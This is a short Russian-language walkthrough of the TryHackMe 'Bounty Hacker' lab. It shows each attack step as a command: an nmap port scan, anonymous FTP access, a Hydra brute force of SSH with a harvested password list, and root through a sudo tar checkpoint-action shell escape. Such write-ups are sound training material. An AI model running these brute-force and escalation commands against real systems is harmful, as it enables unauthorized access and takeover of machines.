# Bounty Hacker

*****

Основная задача - закрепление элементарных базовых навыков: разведки, брутфорса, эскалации привилегий.  
Описание задания можно найти на [TryHackme](https://tryhackme.com/room/cowboyhacker).

### Сканирование и эксплуатация 
Проведение разведки с nmap на предмет наличия открытых портов:

```Bash
sudo nmap -T4  -p- IP-ADDRESS
#После получения сведений о портах
sudo nmap -sV -sC -O -p 21,22,80 $IP-ADDRESS 
```
>Обнаружены открытые порты 21, 22, 80.  
>Получены версии, наименования ПО работающего на открытых портах

Изучаем source code страниц web сайта, не находим ничего интересного.

Пробуем подключится к `ftp` анонимным пользователем:
```Bash
ftp IP-ADDRESS 21
Connected to IP-ADDRESS.
220 (vsFTPd 3.0.3)
Name (IP-ADDRESS:root): anonymous 
230 Login successful.
```
Скачиваем имеющиеся текстовые файлы. В одном из них находим информацию об имени пользователя, второй является списком возможных паролей.

Брутим пароль к `ssh` Гидрой:
```Bash
hydra -l USERNAME -P PASS-LIST IP-ADDRESS ssh
```

Подключаемся к станции, через `sudo -l` узнаём, что можно запускать `tar`. Идём на GTOFBins, получаем информацию об эскплуатации, получаем `root shell`:
```Bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```